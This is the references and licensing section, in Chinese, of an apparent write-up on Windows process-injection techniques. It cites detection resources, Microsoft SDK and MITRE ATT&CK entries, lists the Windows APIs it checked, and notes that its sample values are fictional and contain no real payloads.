- [Sysmon 日志采集 README](../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../检测响应/Sigma规则/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[AtomicRedTeam T1055.004](../../../检测响应/内存驻留与进程执行/AtomicRedTeam/atomics/T1055.004/T1055.004.md)：事件字段、规则方向与 ATT&CK 编号对照。

### 官方文档与标准（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| Windows SDK Downloads / Archive | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads-archive> | Windows SDK 10.0.22621（D02 第 8 节基线） | 官方文档许可见对应页面 |
| Visual Studio / MSVC 工具集 | Microsoft | <https://visualstudio.microsoft.com/vs/> | MSVC 19.3x（VS 2022 x64 工具集，实际版本以 `cl` 输出为准） | 官方工具许可见对应页面 |
| MITRE ATT&CK：T1055、T1055.003、T1055.004 | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055/003/> ；<https://attack.mitre.org/techniques/T1055/004/> | 在线条目 | CC BY-SA 4.0（编号与名称仅作出处标注） |
| RFC 8259 | IETF | <https://www.rfc-editor.org/rfc/rfc8259> | STD 90，2017-12 | IETF Trust 文件许可 |

`NtContinue`、`RtlRestoreContext`、`NtQueueApcThread`、`NtGetContextThread`、`GetProcessMitigationPolicy` 与 `CONTEXT` 结构体字段按 Windows SDK 10.0.22621 头文件与 Microsoft 公开 API 文档核对；`RtlRestoreContext` 在 x64 下的展开逻辑、`CONTEXT_ALL` 与 CET IBT/ShadowStack 的组合约束随 Windows 版本变化，未在本机验证，已在正文标为未核实项。

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、结构体字段、事件编号、NTSTATUS 常量、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对。示例时间戳、句柄权限掩码与示意 PID/TID 均为虚构或靶场默认值；不含真实 C2 地址、令牌、凭据、密钥与真实恶意载荷。

取得日期：2026-12-23。

